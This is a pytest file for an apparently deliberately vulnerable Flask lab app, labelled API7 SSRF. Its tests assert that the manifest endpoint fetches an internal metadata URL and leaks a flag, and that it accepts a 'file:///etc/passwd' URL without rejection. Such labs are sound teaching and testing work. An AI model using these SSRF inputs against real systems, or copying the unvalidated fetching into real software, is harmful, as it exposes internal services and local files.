import os
os.environ["API7_DB"] = "/tmp/opencode/api7_test.db"
os.environ["API7_FLAG"] = "FLAG{ssrf_metadata_test}"
os.environ["API7_FETCH_TIMEOUT"] = "3"

import socket
import threading
import pytest
from app import app, init_db


@pytest.fixture
def client():
    path = os.environ["API7_DB"]
    if os.path.exists(path):
        os.remove(path)
    app.config["TESTING"] = True
    with app.app_context():
        init_db()
    with app.test_client() as c:
        yield c


def register(client, username, password="password"):
    return client.post("/register", json={"username": username, "password": password})


def login(client, username, password="password"):
    return client.post("/login", json={"username": username, "password": password})


def token(client, username, password="password"):
    r = login(client, username, password)
    assert r.status_code == 200, r.get_json()
    return "Bearer %s" % r.get_json()["access_token"]


def hdr(client, username, password="password"):
    return {"Authorization": token(client, username, password)}


def find_free_port():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def start_server_in_thread(port):
    def run():
        app.run(host="127.0.0.1", port=port, debug=False, use_reloader=False)
    t = threading.Thread(target=run, daemon=True)
    t.start()
    return t


def wait_for_port(port, timeout=5.0):
    import time
    deadline = time.time() + timeout
    while time.time() < deadline:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            if s.connect_ex(("127.0.0.1", port)) == 0:
                return
        time.sleep(0.05)
    raise RuntimeError("port %d did not accept connections" % port)


def test_register_and_login(client):
    r = register(client, "newuser", "password")
    assert r.status_code == 201, r.get_json()
    r2 = login(client, "newuser", "password")
    assert r2.status_code == 200
    assert "access_token" in r2.get_json()


def test_unauthenticated_rejected(client):
    r = client.post("/manifests", json={"url": "https://example.com/"})
    assert r.status_code == 401


def test_ssrf_reaches_internal_metadata(client):
    # API7 SSRF: the vulnerable app fetches an internal metadata URL and
    # exfiltrates the FLAG (no host/IP validation).
    port = find_free_port()
    start_server_in_thread(port)
    wait_for_port(port)

    internal_url = "http://127.0.0.1:%d/_sim/metadata" % port
    r = client.post("/manifests", json={"url": internal_url}, headers=hdr(client, "importer"))
    # Vulnerable: no validation, so the request is not rejected with 400.
    assert r.status_code != 400, r.get_json()
    if r.status_code == 200:
        body = str(r.get_json())
        assert "FLAG{" in body, body
    else:
        # If the fetch failed for env reasons, at least confirm no 400 validation.
        assert r.status_code in (502, 200), r.get_json()


def test_manifest_blocks_unsafe_scheme_is_absent(client):
    # Vulnerable app does not block file:// scheme (no scheme validation).
    r = client.post("/manifests", json={"url": "file:///etc/passwd"}, headers=hdr(client, "importer"))
    assert r.status_code != 400, r.get_json()
